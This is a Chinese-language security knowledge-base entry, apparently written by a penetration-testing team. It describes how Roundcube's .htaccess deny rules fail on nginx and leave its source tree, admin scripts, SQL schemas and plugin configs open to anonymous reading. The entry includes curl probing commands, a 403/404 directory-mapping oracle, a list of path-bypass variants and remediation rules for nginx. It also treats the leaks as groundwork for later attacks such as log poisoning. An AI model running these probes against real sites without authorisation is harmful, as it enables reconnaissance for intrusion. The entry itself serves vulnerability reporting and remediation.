# Roundcube（nginx）不解析 .htaccess → 源码树 / bin 管理脚本 / 插件配置契约匿名直读

## 一句话

Roundcube 发行版根目录自带 `.htaccess`，用 `RewriteRule` 对
`.git|.tx|SQL|bin|config|logs|temp|tests|vendor|program/(include|lib|localization|steps)` 全部 `[F]`。
这套 deny **只在 Apache + AllowOverride 生效**；站点由 nginx 提供服务时一条都不执行，于是整套源码树、
`bin/` 管理脚本、插件 `config.inc.php.dist`、`SQL/*.initial.sql`、`.tx/config` 全被当普通静态文件匿名 GET。

边界：这是**结构与逻辑泄露，不是凭据泄露** —— 真实 `/config/config.inc.php` 仍被 PHP 执行（200 / 0 字节）。

## 前置条件

- 目标 Roundcube 站点 443 可达；零账号、零 Cookie、零 Token。
- 必须直连：`curl -sS --noproxy '*' -k`。走本地/平台 mitmproxy 会拿到改写响应或 TLS 中断，造成假阴性。
- 判据只用两个数：`http_code` 与 `size_download`。**字节数就是判据**，不要只看状态码。

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
T=https://mail.<TARGET>
C="curl -sS --noproxy '*' -k -A $UA"
```

## 0. 三发定生死（30 秒判定）

```bash
$C -D h1.txt -o ht.txt -w 'htaccess %{http_code} %{size_download}\n' "$T/public_html/.htaccess"
$C -o /dev/null  -w 'bin      %{http_code} %{size_download}\n'      "$T/bin/update.sh"
$C -o /dev/null  -w 'sample   %{http_code} %{size_download}\n'      "$T/config/config.inc.php.sample"

grep -i '^server:' h1.txt
grep -o 'RewriteRule.*\[F\]' ht.txt
```

**成立三条件（缺一不可）**：

1. `.htaccess` 正文可读，且里面确实有 deny 规则（如
   `RewriteRule ^/?(\.git|\.tx|SQL|bin|config|logs|temp|tests|vendor|program\/(include|lib|localization|steps)) - [F]`）；
2. 响应头 `server: nginx`（或任何不读 .htaccess 的服务器）；
3. 被该规则明确 deny 的路径（`/bin/update.sh` 等）返回 200 且吐源码。

实测基线：`/public_html/.htaccess` → 200 / 2553B；`/bin/update.sh` → 200 / 13026B；
`/config/config.inc.php.sample` → 200 / 2943B。
注意 `/.htaccess` 本身在另一轮对照中为 404 —— **根目录命中路径是 `/public_html/.htaccess`**，别只测 `/` 就判死。

## 1. 根因取证

`/public_html/.htaccess` 原文（节选）直接列出了它自己要保护的全部路径：

```apache
RewriteRule ^/?(\.git|\.tx|SQL|bin|config|logs|temp|tests|vendor|program\/(include|lib|localization|steps)) - [F]
RewriteRule /?(README.*|CHANGELOG.*|SECURITY.*|meta\.json|composer\..*|jsdeps.json)$ - [F]
```

同时所有响应均为 `server: nginx` ⇒ 上述 deny 一条未生效。报告里把「规则原文」和「被违反的每条路径」
成对列出，这比只贴一个 200 更有说服力：**先证明规则存在，再证明规则被违反**。

顺带得到 docroot 布局定性：站点根即源码根（`/temp/..` → 200 渲染首页），
即 `/www/wwwroot/<站点>/` 整棵含 config/logs/temp/bin/SQL/vendor 的源码树就是 web root。

## 2. 可读文件清单（实测尺寸，复用时的对照基线）

| 路径 | 状态 | 字节 | 价值 |
|---|---|---|---|
| /bin/update.sh | 200 | 13026 | config 写入逻辑、升级流程 |
| /bin/deluser.sh | 200 | 4740 | 删号逻辑、users 表字段名 |
| /bin/installto.sh | 200 | 6434 | 安装/迁移逻辑 |
| /bin/cleandb.sh | 200 | 1329 | 库表清理 |
| /bin/initdb.sh | 200 | 1964 | 初始化流程 |
| /config/config.inc.php.sample | 200 | 2943 | **配置契约**（键名与格式） |
| /config/defaults.inc.php | 200 | 494 | 默认配置（部分被 PHP 执行） |
| /plugins/password/config.inc.php.dist | 200 | 19704 | driver/algorithm/db_dsn 用法 |
| /plugins/managesieve/config.inc.php.dist | 200 | 5772 | 同上 |
| /plugins/enigma/config.inc.php.dist | 200 | 2746 | 同上 |
| /SQL/mysql.initial.sql | 200 | 9770 | users/session 表结构 |
| /SQL/postgres.initial.sql | 200 | 10071 | 同上 |
| /SQL/sqlite.initial.sql | 200 | 7206 | 同上 |
| /.tx/config | 200 | 3697 | 上游 transifex 仓库身份 |
| /SECURITY.md | 200 | 1049 | 版本/披露策略线索 |
| /jsdeps.json | 200 | 3973 | 前端依赖矩阵 |
| /skins/elastic/meta.json | 200 | 674 | 皮肤元数据 |
| /skins/elastic/README.md | 200 | 4969 | 模板说明 |
| /program/localization/index.inc | 200 | 6150 | 语言清单 |
| /program/js/app.js | 200 | 320546 | 前端全量逻辑 |
| /skins/elastic/templates/login.html | 200 | 1159 | 登录模板 |
| /INSTALL | 200 | 12714 | 安装说明 |
| /UPGRADING | 200 | 4657 | 升级说明 |
| /composer.json | 200 | 994 | 依赖声明 |

`/logs/.htaccess`、`/temp/.htaccess`、`/config/.htaccess` 各 200 / 164B —— **deny 规则文件自己被当静态文件读出**。

## 3. 目录存在性 oracle（零成本测绘源码树，不用字典）

```bash
$C -o /dev/null -w 'ctrl %{http_code} %{size_download}\n' "$T/zzznotexist43108/"   # 先做阴性对照
for d in temp logs tests tests/Framework plugins skins program vendor vendor/composer vendor/bin program/resources .tx .well-known; do
  printf '%-22s %s\n' "$d" "$($C -o /dev/null -w '%{http_code}/%{size_download}' "$T/$d/")"
done
```

| 响应 | 语义 |
|---|---|
| **403 / 548B**（nginx 原生） | 目录存在、禁止列目录 |
| **404 / 58296B**（统一应用 404 页） | 目录不存在 |
| 200 | 目录可列（更严重） |

实测：存在 `/temp/ /logs/ /tests/ /tests/Framework/ /plugins/ /skins/ /program/ /vendor/ /vendor/composer/ /vendor/bin/ /program/resources/ /.tx/ /.well-known/ /.well-known/acme-challenge/`；
不存在 `/tests/config/ /installer/utils/ /node_modules/ /.idea/ /.vscode/`。

**必做的反假象对照**：`/SQL/.htaccess`、`/program/.htaccess`、`/plugins/.htaccess`、`/vendor/.htaccess`、
`/.htaccess`、`/installer/.htaccess` 均 404 ⇒ 不是「所有路径都 200」的蜜罐式统一响应。

## 4. 边界：未泄露真实凭据（写报告必须带上）

```bash
$C -o /dev/null -w 'cfg     %{http_code} %{size_download}\n' "$T/config/config.inc.php"   # 200 / 0
$C -o /dev/null -w 'auto    %{http_code} %{size_download}\n' "$T/vendor/autoload.php"      # 200 / 0
```

- `/config/config.inc.php` → **200 且 Content-Length 0**：文件存在、被 PHP 执行、无输出 ⇒ 真实 DB/IMAP/SMTP 口令**未泄露**。
  若该路径返回非零字节 PHP 源码，本条立刻升级为 critical（凭据已泄）。
- `.sample` / `.dist` 里出现的 `mysql://roundcube:pass@localhost/roundcubemail`、
  `des_key='rcmail-!24ByteDESkey*Str'`、`imap_host=localhost:143` 等**全部是发行版模板默认值**，禁止当本站凭据上报。
- 25 种 PHP 源码降级变体全部失败：`/config/config.inc.php/`、`/.`、`%2f`、`%2F`、`//config/config.inc.php`、
  `/./config/config.inc.php`、`?x=1` → 均 200/0B；`%00` → 400/150；`%0a`/`%0d%0a`/`;`/`%20`/`%09`/`::$DATA`/`%23`/`%3F`/`%3B`/`%7E`/大小写 → 404 或 400。
- 34 个备份/打包件全 404（`mail.zip`、`mail.tar.gz`、`mail.sql`、`wwwroot.zip`、`backup.zip`、`database.sql`…）；
  已知存在文件加 `.bak`/`~`/`.swp`/`.orig`/`.save` 后缀全 404。

## 5. 影响判定

1. 源码树结构与全部管理脚本可匿名获取，把 N-day 选型从「猜」变成「前提已知」——
   例如 `plugins/password/config.inc.php.dist` 给出 `driver=sql` / `password_algorithm` / `password_db_dsn` 的配置形态，
   若线上同配置且算法为 clear，则改密为明文写入，是一个弱实现前提（**只是前提，需另测**）。
2. 403-vs-404 oracle 可零噪声测绘源码树，不需要字典扫描、不触发大量 404 告警。
3. web root 即源码根，`logs/` 既可写又可读，是日志投毒/session 路径构造类后续路线的前提。

## 6. 失败常见原因

| 现象 | 原因 | 处置 |
|---|---|---|
| 全 000 / TLS unexpected EOF / "200 Connection Established" | 走了代理 | 加 `--noproxy '*'`，或钉源站 IP |
| `/.htaccess` 404 | 根目录无该文件 | 改测 `/public_html/.htaccess`、`/config/.htaccess`、`/logs/.htaccess` |
| `/bin/update.sh` 403 | nginx 有独立的 `location ~ /bin` deny | 试 `/config/config.inc.php.sample`、`/SQL/*.sql`、`/.tx/config` |
| 所有目录都 403 | 全站 403 兜底，不是 oracle | 先打随机名目录，命中 404 才有区分度 |
| 200 但内容是 HTML 首页 | SPA/前端路由兜底 | 看 Content-Type 与首字节，`application/octet-stream` / `text/x-shellscript` 才算真文件 |
| `.htaccess` 200 但规则里没有 deny 段 | 被改写过 / 只是注释 | 以被 deny 路径是否 200 为准，别只看文件存在 |

## 7. 修复面

nginx 侧显式 `location ~ ^/(bin|config|logs|temp|tests|vendor|SQL|\.tx|program/(lib|include)) { deny all; }`，
`location ~ \.(dist|sample|sql|sh|md|json)$ { deny all; }`（白名单放行必要静态资源）；
本质上应当把 web root 收敛到 `public_html/`，而不是把整棵源码树当文档根。

## 8. 与既有条目的分工（避免重复登记）

- **kb#927**（roundcube-1-6-11-unauth-prod-asset-disclosure）：`display_errors=On` 的绝对路径泄露、
  `composer.lock`/`vendor/composer/installed.json` 依赖矩阵、`CHANGELOG.md` 精确版本、`/plugins/<name>/` 403/404 插件 oracle。
- **kb#1005**（roundcube-logs-unauth-readable-near-realtime-oracle）：`logs/` 日志匿名可读与投毒面。
- **本条**：`.htaccess` 在 nginx 下整体失效这一根因，以及 `/bin/*.sh` 管理脚本、插件 `config.inc.php.dist`、
  `.tx/config`、`SQL/*.sql` 与 403/404 目录 oracle。三者互补，同一目标上可顺次执行。